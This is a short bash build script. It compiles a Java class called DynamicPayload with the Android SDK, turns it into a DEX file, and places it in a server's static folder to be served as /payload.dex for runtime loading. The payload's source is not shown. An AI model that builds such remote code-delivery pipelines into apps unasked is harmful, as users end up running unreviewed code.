#!/bin/bash
set -e
SDK_DIR=${ANDROID_HOME:-/home/leul/Android/Sdk}
D8=$SDK_DIR/build-tools/35.0.1/d8
ANDROID_JAR=$SDK_DIR/platforms/android-35/android.jar

echo "Compiling payload..."
javac -source 1.8 -target 1.8 -bootclasspath "$ANDROID_JAR" payload_src/com/example/payload/DynamicPayload.java

echo "Dexing payload..."
$D8 payload_src/com/example/payload/DynamicPayload.class --output payload_src/

echo "Moving payload to server static directory..."
mv payload_src/classes.dex server/src/main/resources/static/payload.dex
echo "Done! Payload hosted at /payload.dex"
